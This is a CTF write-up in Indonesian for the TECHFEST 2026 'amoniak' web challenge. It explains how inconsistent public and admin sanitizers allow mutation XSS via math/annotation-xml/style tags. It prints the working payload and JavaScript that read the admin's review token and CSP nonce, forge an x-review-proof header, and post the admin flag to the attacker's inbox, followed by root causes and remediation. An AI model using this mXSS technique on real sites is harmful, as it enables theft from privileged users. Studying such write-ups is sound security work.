# amoniak

| Field | Keterangan |
| :--- | :--- |
| **Event** | TECHFEST 2026 (Penyisihan) |
| **Kategori** | Web Exploitation |
| **Vulnerability** | Mutation XSS, Sanitizer Inconsistency, CSP Nonce Bypass |
| **Tools** | Browser DevTools, Burp Suite, SHA-256 JS (geraintluff) |

## Ringkasan
Aplikasi notes berbasis Rust memiliki bot admin yang menyimpan flag di endpoint khusus admin. Sanitizer publik dan sanitizer admin memiliki daftar tag berbeda, dan admin merender ulang HTML mentah dari `note.source` (bukan hasil sanitizer publik). Perbedaan ini memungkinkan **mutation XSS** menggunakan tag `math`, `annotation-xml`, dan `style`, yang dipakai untuk mengambil token review serta CSP nonce, menghitung `x-review-proof`, lalu mencuri flag.

## Reconnaissance & Analisis
Diberikan URL dan file ZIP berisi source code:

![Halaman web amoniak](./assets/01.png)

Di source code terlihat ada bot admin. Endpoint flag hanya dapat diakses oleh admin yang memiliki session:

![Bot admin pada source code](./assets/02.png)

Di `main.js`, admin memiliki `secret` yang dijadikan session. XSS biasa via `document.cookie` tidak bisa karena cookie bersifat `HttpOnly`.

Di `markdown.rs`, pada bagian render, `unsafe` bernilai `true`, sehingga input dirender sebagai HTML langsung lalu masuk ke sanitizer:

![markdown.rs: render unsafe](./assets/03.png)

Pada `sanitize.rs` terdapat daftar tag yang diizinkan:

![Daftar tag sanitizer](./assets/04.png)

Tag dibagi 2: *document tags* dan *rich preview tags*. Di preview ada tambahan tag seperti `math`, `annotation-xml`, dan `style`:

![Rich preview tags](./assets/05.png)

Ada 2 mode sanitize, yaitu publik dan review. Dari sini terlihat bahwa tambahan tag hanya diperoleh mode review:

![Dua mode sanitize](./assets/06.png)

Di `notes.rs`, ketika user publik membuat note, note masuk ke sanitizer publik preview, sehingga tag yang tidak diizinkan dihapus:

![notes.rs: sanitizer publik](./assets/07.png)

![notes.rs: potongan kode](./assets/08.png)

Tapi `admin.rs` berbeda: admin tidak merender output sanitizer publik, melainkan mengambil ulang data dari `note.source`, lalu memasukkannya ke sanitizer khusus admin. Jadi tag `math`, `annotation-xml`, `style` dihapus di sisi user, tapi lolos di sisi admin:

![admin.rs: render ulang](./assets/09.png)

Cara admin memanggil flag: endpoint membutuhkan header `x-review-proof`, dan proof dibuat oleh fungsi `review_proof` yaitu `sha256(review-token + ":" + csp-nonce)`. Hint menyebut admin berjalan di internal HTTP, sehingga `crypto.subtle` tidak tersedia dan SHA-256 harus dihitung manual dengan pure JS:

![Hint sha256 dan nonce](./assets/10.png)

Token dan nonce diambil dari meta tag admin:

```javascript
document.querySelector('meta[name=review-token]').content
document.querySelector('meta[name=csp-nonce]').content
```

## Akar Kerentanan

1. **Sanitizer tidak konsisten antar-konteks**: daftar tag untuk publik dan admin berbeda, sehingga HTML yang "aman" di satu sisi menjadi berbahaya di sisi lain.
2. **Re-parse dari sumber mentah**: admin mengambil ulang `note.source` alih-alih hasil sanitasi publik, membuka jalur mutasi DOM.
3. **Mutation XSS (mXSS)**: saat sanitasi, isi `<style>` dianggap teks; setelah atribut `encoding="text/html"` pada `annotation-xml` dihapus sanitizer dan HTML di-parse ulang, tag di dalam `style` berubah menjadi elemen aktif.
4. **CSP nonce dapat dibaca dari DOM**: nonce tersedia di meta tag dan dipakai sebagai bagian proof, sehingga XSS dapat memalsukan header autentikasi.

## Eksploitasi

Payload disusun dengan struktur:

```html
<math>
    <annotation-xml encoding="text/html">
        <style>
            <img src=x onerror="">
        </style>
    </annotation-xml>
</math>
```

Kenapa `<img>` bisa lolos: pada tahap sanitize, isi `style` masih dianggap teks. Atribut `encoding="text/html"` memengaruhi cara isi `style` diproses, dan karena `encoding` bukan atribut yang diizinkan, sanitizer menghapusnya. Setelah itu kode di-parse ulang sehingga tag di dalam `style` menjadi aktif. Perubahan inilah yang disebut *mutation*.

Di dalam `onerror`, payload mengambil token dan nonce admin, menghitung proof dengan SHA-256 pure JS, lalu memanggil endpoint flag:

```javascript
var token = document.querySelector('meta[name=review-token]').content;
var nonce = document.querySelector('meta[name=csp-nonce]').content;
var proof = sha256(token + ':' + nonce);
fetch('/api/admin/flag', {
  headers: { 'x-review-proof': proof }
})
.then(res =>
  res.text().then(txt =>
    fetch('/u/budi/inbox', {
      method: 'POST',
      body: new URLSearchParams({
        body: 'STATUS ' + res.status + ' ' + txt
      })
    })
  )
);
```

Implementasi SHA-256 pure JS diambil dari https://geraintluff.github.io/sha256/. Payload yang berhasil adalah versi satu baris:

![Payload satu baris](./assets/11.png)

Payload dibuat sebagai note, lalu note tersebut direport ke admin. Setelah menunggu sebentar, cek inbox akun sendiri (`budi`) untuk melihat respons endpoint flag:

![Inbox berisi flag](./assets/12.png)

Riwayat sesi AI: https://chat.deepseek.com/share/msj8u76aog6y4mu5kq

## Remediasi

- **Satu sanitizer, satu kebijakan**: gunakan konfigurasi sanitizer yang sama untuk semua peran, atau lebih baik sanitasi ulang pada saat render dengan kebijakan terketat.
- **Jangan re-parse dari sumber mentah**: render dari output sanitizer yang sudah bersih, bukan dari `note.source` asli.
- **Nonce tidak boleh dapat dibaca skrip**: jangan menaruh nilai sensitif di DOM yang dapat diakses JavaScript; gunakan header `Content-Security-Policy` dengan `strict-dynamic` dan nonce yang tidak bisa dieksploitasi sebagai bagian proof.
- **Proof autentikasi harus bergantung pada rahasia server**: hindari membuat proof dari nilai yang tersedia di halaman admin (token + nonce), karena XSS dapat menghitungnya sendiri.

## Flag

```text
TECHFEST2026{mutationggekseses}
```
